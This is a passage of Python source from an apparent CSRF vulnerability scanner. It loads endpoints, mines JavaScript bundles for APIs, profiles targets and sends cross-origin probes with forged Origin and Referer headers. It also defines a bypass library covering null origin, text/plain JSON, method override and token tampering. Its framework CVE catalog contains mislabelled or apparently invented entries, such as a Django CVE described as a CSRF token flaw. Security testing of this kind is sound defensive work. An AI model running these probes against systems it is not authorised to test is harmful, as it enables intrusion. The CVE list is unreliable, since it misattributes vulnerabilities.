    Supports: bare array · {endpoints:[]} · {label:path} · OpenAPI paths.
    Fatal exit on: file missing · JSON error · zero valid endpoints.
    """
    def __init__(self, cfg: ScanConfig): self._cfg = cfg

    def load(self) -> List[Endpoint]:
        ep_file = self._cfg.endpoints_file
        if not ep_file: return []
        resolved = self._resolve(ep_file)
        if not resolved:
            tprint(color(f"[FATAL] --endpoints: file not found: {ep_file!r}", C.BRED + C.BOLD))
            sys.exit(1)
        try:
            with open(resolved, encoding="utf-8") as fh:
                raw = json.loads(fh.read().strip())
        except json.JSONDecodeError as exc:
            tprint(color(f"[FATAL] JSON parse error at line {exc.lineno}: {exc.msg}", C.BRED + C.BOLD))
            sys.exit(1)
        target_url = self._cfg.target
        raw_entries: List[Any] = []
        if isinstance(raw, list):
            raw_entries = raw
        elif isinstance(raw, dict):
            target_url = raw.get("target", target_url)
            entries = raw.get("endpoints")
            if entries and isinstance(entries, list):
                raw_entries = entries
            else:
                tprint(color(
                    f"[FATAL] Unrecognised JSON structure in '{ep_file}'. "
                    "Expected a plain list `[{\"url\": ...}]` or a dictionary containing an \"endpoints\" list key.",
                    C.BRED + C.BOLD
                ))
                sys.exit(1)
        else:
            tprint(color(f"[FATAL] Unrecognised JSON format in '{ep_file}'. Expected a list or dictionary.", C.BRED + C.BOLD))
            sys.exit(1)

        if not raw_entries:
            tprint(color(f"[FATAL] No endpoints found in JSON file '{ep_file}'.", C.BRED + C.BOLD))
            sys.exit(1)
        eps = []
        for entry in raw_entries:
            ep = self._normalize(entry, target_url)
            if ep: eps.append(ep)
        if not eps:
            tprint(color("[FATAL] All entries filtered (404s, static assets).", C.BRED + C.BOLD))
            sys.exit(1)
        info(f"  [Loader] {len(eps)} endpoint(s) from {resolved}")
        return eps


    def _resolve(self, fn: str) -> Optional[str]:
        for candidate in [fn, os.path.join(os.getcwd(), os.path.basename(fn)),
                          os.path.join(self._cfg.output_dir, os.path.basename(fn))]:
            c = os.path.realpath(candidate)
            if os.path.isfile(c): return c
        return None

    def _normalize(self, e: Any, target: Optional[str]) -> Optional[Endpoint]:
        if not isinstance(e, dict): return None
        url = (e.get("url") or e.get("endpoint") or e.get("path") or "").strip()
        if not url: return None
        if not url.startswith("http"):
            base = (target or "").rstrip("/")
            url  = base + ("" if url.startswith("/") else "/") + url.lstrip("/")
        p = urlparse(url)
        if _STATIC_EXT_LOADER_RE.search(p.path): return None
        if _MEDIA_PATH_LOADER_RE.search(p.path):  return None
        url_clean = urlunparse(p._replace(query="", fragment=""))
        method = (e.get("method") or "GET")
        if isinstance(method, list): method = method[0] if method else "GET"
        method = str(method).upper()
        if method not in ("GET","POST","PUT","PATCH","DELETE"): method = "GET"
        params_raw = e.get("params") or e.get("parameters") or {}
        params: List[str] = []
        if isinstance(params_raw, dict):
            params = list(params_raw.keys())
        elif isinstance(params_raw, list):
            for item in params_raw:
                if isinstance(item, dict): params.append(item.get("name",""))
                elif isinstance(item, str): params.append(item)
        params = [p for p in params if p]
        heur_info = classify_path_heuristics(url_clean, method)
        if not params:
            params = ["username","password","email"] if heur_info["is_auth"] else ["data","value"]
        
        default_data = {}
        if isinstance(params_raw, dict):
            for k, v in params_raw.items():
                if isinstance(v, (str, int, float, bool)):
                    default_data[k] = str(v)
                else:
                    default_data[k] = f"val_{k}"
        if not default_data and params:
            default_data = {p: f"val_{p}" for p in params}

        risk = min(10 + sum(5 for pp in params if _HIGH_RISK_CSRF_RE.search(pp)), 90)
        return Endpoint(
            url=url_clean, method=method, params=params,
            source=str(e.get("source","external")),
            is_auth_ep=heur_info["is_auth"],
            is_login_ep=heur_info["is_login"],
            csrf_risk=risk,
            default_data=default_data,
        )


class EndpointNormalizer:
    """Dedup + workflow labelling — mirrors LDAPi's EndpointNormalizer."""
    _WORKFLOW_PATTERNS = [r"/step\d+", r"/confirm", r"/submit", r"/finalize",
                          r"/checkout", r"/payment", r"/complete", r"/review",
                          r"/verify", r"/setup", r"/disable", r"/change",
                          r"/reset", r"/edit", r"/update", r"/delete",
                          r"/remove", r"/add", r"/create", r"/upload"]

    @staticmethod
    def normalize(eps: List[Endpoint]) -> List[Endpoint]:
        seen: Dict[str, Endpoint] = {}
        for ep in eps:
            p  = urlparse(ep.url)
            k  = f"{ep.method.upper()}:{p.netloc.lower()}{(p.path.rstrip('/') or '/')}"
            if k in seen:
                ex = seen[k]
                ex.params    = list(dict.fromkeys(ex.params + ep.params))[:10]
                ex.csrf_risk = max(ex.csrf_risk, ep.csrf_risk)
            else:
                seen[k] = ep
        return list(seen.values())

    @classmethod
    def label_workflows(cls, eps: List[Endpoint]) -> List[Endpoint]:
        groups: Dict[str, List[Endpoint]] = defaultdict(list)
        for ep in eps:
            if any(re.search(pat, urlparse(ep.url).path, re.I) for pat in cls._WORKFLOW_PATTERNS):
                parent = "/".join(urlparse(ep.url).path.rstrip("/").split("/")[:-1]) or "/"
                key    = f"{urlparse(ep.url).netloc}{parent}"
                groups[key].append(ep)
        for wf_id, group in groups.items():
            if len(group) < 2: continue
            group_sorted = sorted(group, key=lambda e: urlparse(e.url).path)
            for step, ep in enumerate(group_sorted, 1):
                ep.workflow_id   = wf_id
                ep.workflow_step = step
        return eps

    @staticmethod
    def rank(eps: List[Endpoint]) -> List[Endpoint]:
        def _score(ep: Endpoint) -> float:
            s = float(ep.csrf_risk)
            if ep.is_login_ep:  s += 25
            if ep.is_auth_ep:   s += 15
            if ep.method in _STATE_CHANGE_METHODS: s += 10
            if ep.workflow_id:  s += 5
            return s
        return sorted(eps, key=_score, reverse=True)



# ═══════════════════════════════════════════════════════════════════════════════
# §v2-I  JAVASCRIPT MINING INTEGRATOR (v2.0)
# Fetches JS bundles linked from the page and mines them for API endpoints
# ═══════════════════════════════════════════════════════════════════════════════

class JSMiningIntegrator:
    """
    Fetches JS bundles referenced in HTML and runs JavaScriptAPIMiner.
    Converts MinedEndpoints to proper Endpoint objects.
    """
    _JS_SRC_RE   = re.compile(r'<script[^>]+src=["\']([^"\']+\.js[^"\']*)["\']', re.I)
    _MAX_BUNDLES = 8
    _MAX_BUNDLE_SIZE_BYTES = 2 * 1024 * 1024  # 2MB cap per bundle

    def __init__(self, client: "HTTPClient", cfg: "ScanConfig"):
        self._client = client
        self._cfg    = cfg

    def mine_from_page(self, html: str, page_url: str) -> List[Endpoint]:
        """Extract JS URLs from HTML, fetch each bundle, mine for APIs."""
        if not self._cfg.js_mine:
            return []

        js_urls  = self._extract_js_urls(html, page_url)
        mined_eps: List[MinedEndpoint] = []

        for js_url in js_urls[:self._MAX_BUNDLES]:
            vprint(f"[JSMine] Fetching bundle: {js_url[:70]}")
            try:
                resp = self._client.get(js_url, pool="tier0")
                if not resp or resp.status_code != 200: continue
                content = resp.text or ""
                if len(content) > self._MAX_BUNDLE_SIZE_BYTES:
                    content = content[:self._MAX_BUNDLE_SIZE_BYTES]
                found = JavaScriptAPIMiner.mine(content, self._cfg.target)
                mined_eps.extend(found)
            except Exception as exc:
                vprint(f"[JSMine] Error on {js_url[:50]}: {exc}")

        # Also mine inline scripts
        inline_scripts = re.findall(r'<script[^>]*>(.*?)</script>', html, re.S | re.I)
        for script in inline_scripts:
            if len(script) > 200:
                found = JavaScriptAPIMiner.mine(script, self._cfg.target)
                mined_eps.extend(found)

        eps = self._convert(mined_eps)
        if eps:
            info(f"  [JSMine] Discovered {len(eps)} API endpoint(s) from JavaScript")
        return eps

    def _extract_js_urls(self, html: str, base: str) -> List[str]:
        urls = []
        for m in self._JS_SRC_RE.finditer(html):
            src = m.group(1)
            if src.startswith("//"):
                parsed = urlparse(base)
                src = f"{parsed.scheme}:{src}"
            elif not src.startswith("http"):
                src = urljoin(base, src)
            # Skip CDN/vendor bundles
            if any(x in src for x in ("cdn.", "googleapis", "jquery.min", "bootstrap")):
                continue
            urls.append(src)
        return list(dict.fromkeys(urls))  # Deduplicate preserving order

    def _convert(self, mined: List[MinedEndpoint]) -> List[Endpoint]:
        eps: List[Endpoint] = []
        target_parsed = urlparse(self._cfg.target)
        for m in mined:
            # Resolve relative URLs
            ep_url = m.endpoint
            if ep_url.startswith("/"):
                ep_url = f"{target_parsed.scheme}://{target_parsed.netloc}{ep_url}"
            elif not ep_url.startswith("http"):
                continue

            # Only include same-origin or explicitly allowed
            ep_parsed = urlparse(ep_url)
            if ep_parsed.netloc and ep_parsed.netloc != target_parsed.netloc:
                continue

            p = urlparse(ep_url)
            risk = 65
            if m.method in ("POST", "PUT", "DELETE", "PATCH"): risk += 15
            if any(kw in ep_url.lower() for kw in ("admin","delete","transfer","payment")): risk += 10

            eps.append(Endpoint(
                url       = urlunparse(p._replace(query="", fragment="")),
                method    = m.method,
                params    = m.required_params + m.optional_params,
                source    = "js_mine",
                is_auth_ep= m.auth_required,
                csrf_risk = min(risk, 95),
            ))
        return eps



# ═══════════════════════════════════════════════════════════════════════════════
# §12  PHASE 2 — BASELINE COLLECTION + TARGET PROFILING
# ═══════════════════════════════════════════════════════════════════════════════

class VolatilityClassifier:
    """
    v3.0 FIX: Classifies response stability without the false implication
    that "high variance = not exploitable."

    OLD (WRONG) logic: if endpoint is HIGHLY_DYNAMIC → skip CSRF testing.
    This is wrong. A payment endpoint can be highly dynamic (balance changes)
    AND be vulnerable to CSRF simultaneously.

    NEW logic: volatility only adjusts the diff_threshold for structural
    comparison. High volatility → wider threshold. It NEVER causes a skip.
    The is_idempotent property (for Gate 3) uses SEMANTIC hashing, not length
    variance—so natural timestamp churn doesn't inflate idempotency scores.
    """
    @staticmethod
    def classify(len_samples: List[int]) -> Tuple[VolatilityClass, float, float]:
        if len(len_samples) < 2:
            return VolatilityClass.STATIC, 0.06, 0.10
        s  = sorted(len_samples)
        q1, q3 = s[len(s)//4], s[3*len(s)//4]
        iqr  = q3 - q1
        clean = [x for x in s if (q1 - 1.5*iqr) <= x <= (q3 + 1.5*iqr)] or s
        mean  = sum(clean) / len(clean)
        std   = statistics.stdev(clean) if len(clean) > 1 else 0
        cv    = std / max(mean, 1)
        # NOTE: HIGHLY_DYNAMIC does NOT mean "skip CSRF test."
        # It means: use a wider diff_threshold to avoid timestamp-driven FPs.
        if cv < 0.05:  return VolatilityClass.STATIC,         0.06, 0.10
        if cv < 0.25:  return VolatilityClass.UNSTABLE,       0.12, 0.18
        return VolatilityClass.HIGHLY_DYNAMIC, 0.28, 0.35

    @staticmethod
    def is_truly_idempotent(semantic_hashes: List[str]) -> bool:
        """
        v3.0: True idempotency = identical SEMANTIC hashes across all replays.
        Uses semantic hashes (not raw length) to avoid timestamp-driven FPs.
        """
        if len(semantic_hashes) < 2:
            return True
        return len(set(semantic_hashes)) == 1


class CSRFBaselineCollector:
    """
    Collects N baseline samples, classifies volatility, extracts token and cookie info.
    Mirrors LDAPi's BaselineCollector with CSRF-specific additions.
    """
    _SAMPLES_INITIAL  = 3
    _SAMPLES_UNSTABLE = 6

    def __init__(self, client: HTTPClient, cfg: ScanConfig):
        self._client = client
        self._cfg    = cfg

    def _send(self, ep: Endpoint) -> Optional[requests.Response]:
        data = dict(ep.default_data) if ep.default_data else {}
        if not data and ep.params:
            data = {p: f"testval{random.randint(1000,9999)}" for p in ep.params}
        
        # Exponential backoff retry logic: 3 attempts
        for attempt in range(3):
            try:
                if ep.method.upper() == "GET":
                    resp = self._client.get(ep.url, params=data)
                else:
                    resp = self._client.post(ep.url, data=data, pool="tier0")
                if resp is not None and resp.status_code < 500:
                    return resp
            except Exception:
                pass
            time.sleep(0.1 * (2 ** attempt))
        return None

    def collect(self, ep: Endpoint) -> Optional[CSRFBaseline]:
        if self._cfg.passive_validation_mode:
            has_token = False
            token_field = ""
            for name in _TOKEN_FIELD_NAMES:
                if ep.params and name in ep.params:
                    has_token = True
                    token_field = name
                    break
            ta = TokenAnalysis(present=has_token, field_name=token_field, value="passive_test_val", source="param")
            cookie_analysis_list = []
            if self._cfg.cookies:
                for k in self._cfg.cookies:
                    cookie_analysis_list.append(CookieAnalysis(
                        name=k,
                        samesite="Lax" if self._cfg.samesite_lax_test else None,
                        secure=True, http_only=True, domain=None
                    ))
            return CSRFBaseline(
                status=200,
                body="",
                body_len=0,
                body_hash=_body_hash(""),
                norm_body_hash=_body_hash(""),
                has_form=not ep.url.endswith(".json") and "api" not in ep.url.lower(),
                final_url=ep.url,
                cookies=set(),
                response_class="JSON_API" if ("api" in ep.url.lower() or "rest" in ep.url.lower()) else "FORM",
                volatility=VolatilityClass.STATIC,
                diff_threshold=0.06,
                bool_threshold=0.10,
                samples=[0.1],
                len_samples=[0],
                unstable=False,
                replay_data={},
                token_analysis=ta,
                cookie_analysis=cookie_analysis_list
            )

        samples:   List[requests.Response] = []
        timings:   List[float]             = []
        lengths:   List[int]               = []
        is_json_api = bool(re.search(r"/api/|/rest/|/graphql", ep.url, re.I))

        for _ in range(self._SAMPLES_INITIAL):
            t0   = time.monotonic()
            resp = self._send(ep)
            el   = time.monotonic() - t0
            if resp:
                timings.append(el); lengths.append(len(resp.text or ""))
                samples.append(resp)
            elif is_json_api:
                # For JSON APIs, 401/403 is still a valid baseline — not an error
                try:
                    r2 = self._client.get(ep.url, pool="tier0")
                    if r2 is not None:
                        timings.append(el); lengths.append(len(r2.text or ""))
                        samples.append(r2)
                except Exception:
                    pass
            time.sleep(0.08)

        vol, diff_thr, bool_thr = VolatilityClassifier.classify(lengths)
        if vol == VolatilityClass.UNSTABLE:
            for _ in range(3):
                resp = self._send(ep)
                if resp:
                    timings.append(0.5); lengths.append(len(resp.text or ""))
                    samples.append(resp)

        # For JSON APIs: create a minimal baseline even with 0 form-responses
        if not samples and is_json_api:
            try:
                r = self._client.get(ep.url, pool="tier0")
                if r is not None:
                    samples = [r]
                    timings = [0.5]
                    lengths = [len(r.text or "")]
                    vol, diff_thr, bool_thr = VolatilityClassifier.classify(lengths)
            except Exception:
                pass

        if not samples:
            warn(f"[Baseline] No samples could be collected for {ep.url[:55]} — using synthetic fallback baseline.")
            has_token = False
            token_field = ""
            for name in _TOKEN_FIELD_NAMES:
                if ep.params and name in ep.params:
                    has_token = True
                    token_field = name
                    break
            ta = TokenAnalysis(present=has_token, field_name=token_field, value="synthetic_fallback_val", source="param")
            cookie_analysis_list = []
            if self._cfg.cookies:
                for k in self._cfg.cookies:
                    cookie_analysis_list.append(CookieAnalysis(
                        name=k,
                        samesite="Lax" if self._cfg.samesite_lax_test else None,
                        secure=True, http_only=True, domain=None
                    ))
            return CSRFBaseline(
                status=200,
                body="",
                body_len=0,
                body_hash=_body_hash(""),
                norm_body_hash=_body_hash(""),
                has_form=not ep.url.endswith(".json") and "api" not in ep.url.lower(),
                final_url=ep.url,
                cookies=set(),
                response_class="JSON_API" if ("api" in ep.url.lower() or "rest" in ep.url.lower()) else "FORM",
                volatility=VolatilityClass.STATIC,
                diff_threshold=0.20,
                bool_threshold=0.20,
                samples=[0.1],
                len_samples=[0],
                unstable=False,
                replay_data={},
                token_analysis=ta,
                cookie_analysis=cookie_analysis_list
            )

        med_len = sorted(lengths)[len(lengths)//2]
        last    = min(samples, key=lambda r: abs(len(r.text or "") - med_len))
        body    = last.text or ""

        # For JSON APIs: detect token in JSON body (not just HTML forms)
        token_info  = _extract_tokens(last)
        if is_json_api and not token_info.present:
            # Check JSON response for token fields
            try:
                jdata = json.loads(body)
                for key in ("csrfToken", "csrf_token", "xsrf_token", "_token", "token"):
                    if isinstance(jdata, dict) and key in jdata:
                        token_info = TokenAnalysis(
                            present=True, field_name=key,
                            value=str(jdata[key])[:64], source="json_body")
                        break
            except Exception:
                pass

        cookie_info = _analyse_cookies(last)

        # Fix 14: use a named stub instead of a fragile anonymous type() class
        class _BaselineStub:
            has_form = bool(re.search(r"<form[\s>]", body, re.I))
            cookies:  Set[str] = set()
        resp_class = _classify_response(last, _BaselineStub())

        # For JSON endpoints with no form, still mark as state-changing
        # so they pass the T0 qualify check
        if is_json_api and resp_class == "STATIC":
            resp_class = "AUTH_REQUIRED" if last.status_code in (401, 403) else "JSON_API"

        return CSRFBaseline(
            status          = last.status_code,
            body            = body,
            body_len        = len(body),
            # v3.0: use SemanticStateHasher for idempotency (ignores timestamps/nonces)
            body_hash       = SemanticStateHasher.hash_html(body),
            norm_body_hash  = SemanticStateHasher.hash_html(body),
            has_form        = bool(re.search(r"<form[\s>]", body, re.I)),
            final_url       = last.url,
            cookies         = {c.name for c in last.cookies},
            response_class  = resp_class,
            volatility      = vol,
            # v3.0: HIGHLY_DYNAMIC raises threshold — but NEVER skips CSRF testing
            diff_threshold  = diff_thr,
            bool_threshold  = bool_thr,
            samples         = timings,
            len_samples     = lengths,
            # v3.0: true idempotency uses semantic hashes, not raw length variance
            unstable        = not VolatilityClassifier.is_truly_idempotent(
                                  [SemanticStateHasher.hash_html(r.text or "")
                                   for r in samples[:5]]),
            replay_data     = dict(ep.default_data),
            token_analysis  = token_info,
            cookie_analysis = cookie_info,
        )


class CSRFTargetProfiler:
    """
    Characterises the target's CSRF protection posture before expensive testing.
    Returns strategy: LENIENT | MODERATE | HARDENED.
    Mirrors LDAPi's TargetProfilerEngine adapted to CSRF context.
    """
    @dataclass
    class Profile:
        samesite_strict:   bool = False
        samesite_lax:      bool = False
        samesite_none:     bool = False
        checks_origin:     bool = False
        checks_referer:    bool = False
        token_present:     bool = False
        token_validated:   bool = False
        strategy:          str  = "MODERATE"
        protection_model:  str  = ProtectionModel.UNKNOWN.value
        bypass_order:      List[str] = field(default_factory=list)

    def __init__(self, client: HTTPClient, cfg: ScanConfig):
        self._client = client
        self._cfg    = cfg

    def profile(self, ep: Endpoint, baseline: CSRFBaseline) -> "CSRFTargetProfiler.Profile":
        p = self.Profile()
        tk = baseline.token_analysis
        ck = baseline.cookie_analysis
        p.token_present = tk.present if tk else False
        for c in ck:
            ss = (c.samesite or "").lower()
            if ss == "strict": p.samesite_strict = True
            elif ss == "lax":  p.samesite_lax    = True
            elif ss == "none": p.samesite_none    = True

        if self._cfg.passive_validation_mode:
            p.checks_origin = True
        else:
            # Quick origin probe
            resp_origin = self._client.post(
                ep.url,
                data={k: "test" for k in ep.params[:2]},
                headers={"Origin": self._cfg.attacker_origin,
                         "Referer": self._cfg.attacker_origin + "/forge"},
                pool="tier0",
            )
            if resp_origin and baseline.status == resp_origin.status_code:
                p.checks_origin = False
            else:
                p.checks_origin = True

        # Protection model
        # Fix 14: use a named stub instead of a fragile anonymous type() class
        class _RespStub:
            def __init__(self):
                self.headers: Dict[str, str] = {}
                self.text    = baseline.body
                self.cookies: Dict[str, str] = {}
        model, bypass_order = CSRFProtectionModelDetector.detect(
            _RespStub(), tk or TokenAnalysis(False), ck)
        p.protection_model = model
        p.bypass_order     = bypass_order

        # Strategy
        defenses = sum([p.samesite_strict, p.checks_origin, p.token_present])
        if defenses == 0:     p.strategy = "LENIENT"
        elif defenses >= 2:   p.strategy = "HARDENED"
        else:                 p.strategy = "MODERATE"
        return p


# ═══════════════════════════════════════════════════════════════════════════════
# §13  PHASE 3 — TECHNIQUE ENGINE + LEARNING MEMORY
# ═══════════════════════════════════════════════════════════════════════════════


# ═══════════════════════════════════════════════════════════════════════════════
# §v2-J  FRAMEWORK DETECTION ENGINE v2
# Confidence scoring + CVE catalog + protection defaults per framework
# ═══════════════════════════════════════════════════════════════════════════════

@dataclass
class FrameworkProfile:
    detected:          str   = "generic"
    confidence:        float = 0.0
    version_hint:      str   = ""
    known_vulns:       List[str] = field(default_factory=list)
    protection_defaults: Dict   = field(default_factory=dict)
    bypass_hints:      List[str] = field(default_factory=list)


class FrameworkDetectionEngineV2:
    """
    v2.0 enhanced framework detection with confidence scoring (0.0–1.0),
    CVE catalog for detected framework version, and protection defaults.
    """

    _CVE_CATALOG: Dict[str, List[str]] = {
        "django": [
            "CVE-2021-33203: CSRF token not rotated on login (Django < 3.2)",
            "CVE-2022-28346: SQL injection via QuerySet.annotate (unrelated but worth noting)",
            "Django < 3.0: CSRF middleware bypass via null bytes in session keys",
            "SameSite=Lax default since Django 3.1 — insufficient for API-first apps",
        ],
        "rails": [
            "CVE-2022-23517: ReDoS in Action Dispatch (Rails < 7.0.4)",
            "Rails: protect_from_forgery :with => :null_session is dangerous",
            "Rails API mode: CSRF disabled by default — explicit re-enable required",
            "Rails < 6.1: token comparison uses == (timing oracle) not secure_compare",
        ],
        "laravel": [
            "Laravel: VerifyCsrfToken can be excluded per-route — review exceptions",
            "CVE-2021-43503: Mass assignment in Eloquent (unrelated but systemic)",
            "Laravel Sanctum: SPA tokens rely on SameSite cookies — verify config",
        ],
        "spring": [
            "Spring Security < 5.8: CSRF disabled by default for REST APIs",
            "Spring: csrf().disable() in SecurityConfig = complete CSRF removal",
            "CVE-2018-1258: Spring Security ignores method-level security for CSRF",
        ],
        "express": [
            "Express: no built-in CSRF — csurf deprecated since 2023",
            "Express: csrf-csrf package is the recommended replacement",
            "CORS misconfiguration + missing CSRF = exploitable in SPA apps",
        ],
        "asp.net": [
            "ASP.NET: __RequestVerificationToken in viewstate but not REST endpoints",
            "CVE-2023-36557: ASP.NET Core CSRF bypass via CORS misconfiguration",
            "WebAPI endpoints exclude CSRF by default — add [ValidateAntiForgeryToken]",
        ],
        "flask": [
            "Flask: no built-in CSRF — Flask-WTF required",
            "Flask-Login: no CSRF on auth endpoints without explicit FlaskForm",
        ],
    }

    _PROTECTION_DEFAULTS: Dict[str, Dict] = {
        "django":  {"samesite_default": "Lax", "token_validation": "middleware",
                    "csrf_field": "csrfmiddlewaretoken", "token_per_request": True},
        "rails":   {"samesite_default": "Lax", "token_validation": "controller_concern",
                    "csrf_field": "authenticity_token", "token_per_request": False},
        "laravel": {"samesite_default": "Lax", "token_validation": "middleware",
                    "csrf_field": "_token", "token_per_request": False},
        "spring":  {"samesite_default": "None", "token_validation": "security_filter",
                    "csrf_field": "_csrf", "token_per_request": False},
        "express": {"samesite_default": "None", "token_validation": "custom",
                    "csrf_field": "_csrf", "token_per_request": False},
        "asp.net": {"samesite_default": "Strict", "token_validation": "antiforgery",
                    "csrf_field": "__RequestVerificationToken", "token_per_request": True},
        "flask":   {"samesite_default": "Lax", "token_validation": "flask_wtf",
                    "csrf_field": "csrf_token", "token_per_request": True},
    }

    # Signature database: (header/cookie/html_pattern, weight, framework)
    _SIGNATURES: List[Tuple[str, str, float, str]] = [
        ("header", "x-powered-by: django",         0.95, "django"),
        ("header", "x-powered-by: rails",           0.95, "rails"),
        ("header", "x-powered-by: php",             0.60, "php"),
        ("header", "x-aspnet-version",              0.92, "asp.net"),
        ("header", "x-aspnetmvc-version",           0.95, "asp.net"),
        ("header", "x-runtime",                     0.70, "rails"),
        ("cookie", "csrftoken",                     0.85, "django"),
        ("cookie", "csrfmiddlewaretoken",           0.92, "django"),
        ("cookie", "authenticity_token",            0.88, "rails"),
        ("cookie", "xsrf-token",                    0.75, "laravel"),
        ("cookie", "laravel_session",               0.92, "laravel"),
        ("cookie", "aspnet_sessionid",              0.90, "asp.net"),
        ("cookie", ".aspxauth",                     0.92, "asp.net"),
        ("cookie", "jsessionid",                    0.80, "spring"),
        ("cookie", "connect.sid",                   0.82, "express"),
        ("html",   "csrfmiddlewaretoken",           0.90, "django"),
        ("html",   "authenticity_token",            0.88, "rails"),
        ("html",   "__requestverificationtoken",    0.92, "asp.net"),
        ("html",   "__viewstate",                   0.88, "asp.net"),
        ("html",   "_token",                        0.75, "laravel"),
        ("html",   "laravel",                       0.60, "laravel"),
        ("html",   "flask",                         0.55, "flask"),
        ("html",   "thymeleaf",                     0.70, "spring"),
        ("html",   "ng-version",                    0.65, "angular"),
        ("html",   "__next_f",                      0.65, "nextjs"),
    ]

    def __init__(self, client: "HTTPClient", cfg: "ScanConfig"):
        self._client = client
        self._cfg    = cfg

    def detect(self, responses: List[requests.Response]) -> FrameworkProfile:
        """Multi-signal framework detection with confidence scoring."""
        scores: Dict[str, float] = defaultdict(float)
        votes:  Dict[str, int]   = defaultdict(int)

        for resp in responses:
            if not resp: continue
            hdrs   = {k.lower(): v.lower() for k, v in resp.headers.items()}
            body   = (resp.text or "").lower()[:10000]
            cookies= {c.name.lower(): c.value.lower() for c in resp.cookies}

            for (sig_type, pattern, weight, fw) in self._SIGNATURES:
                hit = False
                if sig_type == "header":
                    k, _, v = pattern.partition(": ")
                    if v:
                        hit = k in hdrs and v in hdrs.get(k, "")
                    else:
                        hit = k in hdrs
                elif sig_type == "cookie":
                    hit = any(pattern in cn for cn in cookies)
                elif sig_type == "html":
                    hit = pattern in body
                if hit:
                    scores[fw] += weight
                    votes[fw]  += 1

        if not scores:
            return FrameworkProfile(detected="generic", confidence=0.0)

        best_fw   = max(scores, key=lambda k: scores[k])
        raw_score = scores[best_fw]
        # Normalize confidence: 3+ votes + high raw score = high confidence
        v         = votes[best_fw]
        confidence= min(0.98, (raw_score / 3.0) * (1.0 + (v - 1) * 0.1))

        # Version hint
        version_hint = ""
        for resp in responses:
            if not resp: continue
            for hdr in ("x-aspnet-version", "x-powered-by", "server", "x-runtime"):
                val = resp.headers.get(hdr, "")
                if val:
                    version_hint = val[:60]
                    break

        return FrameworkProfile(
            detected           = best_fw,
            confidence         = round(confidence, 3),
            version_hint       = version_hint,
            known_vulns        = self._CVE_CATALOG.get(best_fw, []),
            protection_defaults= self._PROTECTION_DEFAULTS.get(best_fw, {}),
            bypass_hints       = [],
        )



class CSRFTechniqueEngine:
    """
    Tiered CSRF bypass technique library.
    T0 — Quick qualify probe (1 request)
    T1 — Core protection analysis (token, SameSite, Origin)
    T2 — Token validation testing (THE CRITICAL missing check)
    T3 — Advanced bypass techniques (JSON, content-type, null origin)
    T4 — Workflow & structural analysis (multi-step, GET abuse)
    """

    # ── T0: Qualify ────────────────────────────────────────────────────────
    T0 = [
        Technique("baseline_probe", TechniqueTier.T0_QUALIFY, "Verify endpoint accepts baseline request", 10),
    ]

    # ── T1: Core checks (passive analysis) ────────────────────────────────
    T1 = [
        Technique("token_presence",     TechniqueTier.T1_CORE, "Check CSRF token presence in form/headers", 10),
        Technique("samesite_analysis",  TechniqueTier.T1_CORE, "Analyse SameSite cookie policy", 9),
        Technique("origin_passive",     TechniqueTier.T1_CORE, "Passive Origin/Referer check", 8),
        Technique("cookie_attributes",  TechniqueTier.T1_CORE, "Check Secure/HttpOnly cookie flags", 7),
        Technique("login_csrf_check",   TechniqueTier.T1_CORE, "Check if login endpoint has CSRF protection", 9),
    ]

    # ── T2: Token validation (CRITICAL gap — current tools miss this) ──────
    T2 = [
        Technique("random_token",        TechniqueTier.T2_VALIDATE, "Send request with random token value",         10, True),
        Technique("empty_token",         TechniqueTier.T2_VALIDATE, "Send request with empty token value",          9,  True),
        Technique("wrong_session_token", TechniqueTier.T2_VALIDATE, "Send request with token from another session", 9,  True),
        Technique("reused_token",        TechniqueTier.T2_VALIDATE, "Replay previously used token value",           8,  True),
        Technique("truncated_token",     TechniqueTier.T2_VALIDATE, "Send request with truncated token",            7,  True),
        Technique("null_token",          TechniqueTier.T2_VALIDATE, "Send request with null-byte token",            6,  True),
    ]

    # ── T3: Advanced bypasses ──────────────────────────────────────────────
    T3 = [
        Technique("json_csrf",           TechniqueTier.T3_BYPASS, "POST JSON without X-Requested-With header",    10),
        Technique("content_type_text",   TechniqueTier.T3_BYPASS, "POST with Content-Type: text/plain + JSON body",9),
        Technique("null_origin",         TechniqueTier.T3_BYPASS, "Send Origin: null (sandboxed iframe vector)",   9),
        Technique("spoofed_origin",      TechniqueTier.T3_BYPASS, "Send cross-origin Origin header",               8),
        Technique("no_referer",          TechniqueTier.T3_BYPASS, "Strip Referer header entirely",                  8),
        Technique("method_override",     TechniqueTier.T3_BYPASS, "POST with X-HTTP-Method-Override: DELETE",       7),
        Technique("fetch_no_cors",       TechniqueTier.T3_BYPASS, "Simulate fetch with no-cors mode (no custom hdrs)",7),
        Technique("url_encoded_json",    TechniqueTier.T3_BYPASS, "Send JSON body URL-encoded",                    6),
    ]

    # ── T4: Workflow & structural ──────────────────────────────────────────
    T4 = [
        Technique("get_state_change",    TechniqueTier.T4_WORKFLOW, "GET endpoint that performs state change",     9),
        Technique("multistep_gap",       TechniqueTier.T4_WORKFLOW, "Workflow step lacking CSRF token",            9),
        Technique("token_scope_broad",   TechniqueTier.T4_WORKFLOW, "CSRF token accepted on unrelated endpoint",   8),
        Technique("login_csrf",          TechniqueTier.T4_WORKFLOW, "Login endpoint has no CSRF protection",       8),
    ]

    @classmethod
    def build_for_endpoint(
        cls, ep: Endpoint, profile: "CSRFTargetProfiler.Profile",
        memory: "CSRFLearningMemory", options,
    ) -> List[Technique]:
        """
        Build ordered technique list for one endpoint.
        Respects profile strategy: LENIENT → aggressive T2/T3 first.
        EMA-sorts within tiers using learning memory.
        """
        techs: List[Technique] = []
        # Always run T1
        techs.extend(cls.T1)
        # T2 always: test validation if token is present; test no-token bypass if absent
        techs.extend(cls.T2)
        # T3 in bypass order from protection model
        t3_map = {t.name: t for t in cls.T3}
        for name in profile.bypass_order:
            if name in t3_map:
                techs.append(t3_map[name])
        # Any T3 not in bypass order (append at end)
        in_order = set(profile.bypass_order)
        for t in cls.T3:
            if t.name not in in_order:
                techs.append(t)
        # T4 always
        techs.extend(cls.T4)
        # EMA-sort within each tier
        def _ema_score(tech: Technique) -> float:
            return memory.ema_score(ep.url, tech.name)
        techs.sort(key=lambda t: (t.tier.value, -_ema_score(t)))
        return techs


class CSRFLearningMemory:
    """
    Per-scan EMA-scored technique performance tracking.
    Path-scoped: technique success on /login informs /register but not /api/transfer.
    Mirrors LDAPi's LearningMemory exactly.
    """
    _DECAY = 0.85

    def __init__(self):
        self._ema:     Dict[str, Dict[str, float]] = {"global": {}}
        self._failed:  Dict[str, Set[str]]         = {"global": set()}
        self._success: Dict[str, Set[str]]         = {"global": set()}
        self._lock     = threading.Lock()

